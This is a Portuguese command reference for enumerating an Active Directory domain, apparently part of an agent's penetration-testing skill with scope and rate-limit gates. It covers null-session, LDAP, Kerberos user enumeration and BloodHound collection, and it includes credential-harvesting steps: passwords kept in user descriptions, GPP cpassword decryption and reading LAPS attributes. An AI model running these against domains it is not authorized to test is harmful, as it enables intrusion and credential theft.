# Enumeração do domínio: comandos

Serve aos passos 2 a 4 do `SKILL.md`. Os gates (coleta em escala, limite de taxa, saldo de tentativas) estão lá e valem para tudo abaixo. `<dc>` é o DC em escopo; `corp.local` é marcador.

## Sem credencial

```bash
nxc smb <dc>                                              # nome, domínio, assinatura SMB, build
ldapsearch -x -H ldap://<dc> -s base namingcontexts       # contextos LDAP sem bind
rpcclient -U '' -N <dc>                                   # querydominfo, enumdomusers se a sessão nula abrir
enum4linux-ng -A <dc>                                     # usuários, grupos, shares, política por sessão nula
nxc smb <dc> -u '' -p '' --pass-pol                       # política de senha, se a sessão nula permitir
```

Cada linha acima é uma conexão anônima; não consome saldo de conta, mas `enum4linux-ng -A` faz muitas consultas: respeite "Limite de taxa".

Coleta em escala (gate próprio):

```bash
nxc smb <dc> -u '' -p '' --rid-brute                      # percorre RIDs
kerbrute userenum -d corp.local --dc <dc> nomes-da-organizacao.txt
```

Use uma lista montada a partir do padrão de nomes da organização (e-mails, assinaturas, saída da sessão nula), não uma lista genérica de milhões: o resultado é o mesmo e o volume no KDC é centenas de vezes menor. `userenum` não envia senha e não incrementa `badPwdCount`; `passwordspray` e `bruteuser` incrementam.

## Com credencial

A primeira autenticação com a credencial é uma tentativa: some a linha no saldo.

```bash
nxc smb <dc> -u <user> -p '<senha>' --pass-pol            # threshold, janela de observação, duração do bloqueio
nxc smb <dc> -u <user> -p '<senha>' --users --groups
nxc smb <dc> -u <user> -p '<senha>' --shares              # só no DC; varrer shares de outros hosts é escala

# Contas com SPN e contas sem pré-autenticação, só leitura (não pede ticket):
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName memberOf
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName

# Descrições costumam guardar senha em claro:
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(objectClass=user)' sAMAccountName description

# Contador de falhas por conta, antes de qualquer spraying:
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(objectClass=user)' sAMAccountName badPwdCount lockoutTime
```

`nxc ldap --kerberoasting` e `--asreproast` pedem os tickets: não são enumeração e ficam em [credenciais-kerberos.md](credenciais-kerberos.md).

## BloodHound

```bash
# Padrão: só LDAP contra o DC (usuários, grupos, ACL, trusts, delegation)
bloodhound-python -u <user> -p '<senha>' -d corp.local -ns <dc> -c DCOnly --zip

# Coleta em escala: acrescenta sessões e grupos locais, conectando em cada computador do domínio
bloodhound-python -u <user> -p '<senha>' -d corp.local -ns <dc> -c All --zip
nxc ldap <dc> -u <user> -p '<senha>' --bloodhound --collection All --dns-server <dc>
```

No Windows: `SharpHound.exe -c DCOnly` ou `-c All`, com a mesma distinção. Registre no `log.md` o método e o horário da coleta; refaça a coleta restrita a cada credencial nova, porque ACL legível muda com quem pergunta.

Consultas de partida: caminho mais curto dos principais marcados como controlados até o objetivo; ACL de saída desses principais; contas com delegation; contas com SPN em grupos privilegiados.

Conferir uma aresta no objeto:

```bash
dacledit.py -action read -target '<objeto>' -principal '<quem>' corp.local/<user>:'<senha>' -dc-ip <dc>
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(sAMAccountName=<objeto>)' userAccountControl msDS-AllowedToDelegateTo msDS-AllowedToActOnBehalfOfOtherIdentity
```

## GPP em SYSVOL

Preferências de Política de Grupo antigas guardam senha em `cpassword`, cifrada com chave publicada pela Microsoft.

```bash
nxc smb <dc> -u <user> -p '<senha>' -M gpp_password       # módulo não conferido nesta revisão
# manual: localizar Groups.xml, Services.xml, ScheduledTasks.xml em \\<dc>\SYSVOL e
gpp-decrypt '<cpassword>'
```

A senha decifrada é credencial obtida: registre a origem e valide uma vez na conta a que pertence. Testá-la em outras contas é spraying.

## Senha de LAPS

A senha do administrador local gerida pelo LAPS é atributo do objeto de computador, legível só por quem recebeu o direito. Lê-la é obter credencial: depende de "Dados e credenciais", e peça a de um host nomeado, não a de todos.

```bash
# não verificado nesta revisão: atributo `ms-Mcs-AdmPwd` no LAPS legado; no Windows LAPS, `msLAPS-Password` (ou a variante cifrada)
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'dc=corp,dc=local' \
  '(sAMAccountName=<HOST_NOMEADO>$)' ms-Mcs-AdmPwd msLAPS-Password
```

Sem o direito de leitura o atributo simplesmente não vem: é "sem resposta" para a senha, não ausência de LAPS. Usar a senha lida no host é reúso, de `post-exploitation`.

## Trusts (leitura)

```bash
ldapsearch -x -H ldap://<dc> -D '<user>@corp.local' -w '<senha>' -b 'CN=System,dc=corp,dc=local' \
  '(objectClass=trustedDomain)' name trustDirection trustType trustAttributes
```

No Windows: `nltest /domain_trusts`, `Get-DomainTrust` (PowerView). O `nxc ldap --dc-list` lista DCs; se também lista trusts depende da versão e não foi conferido.
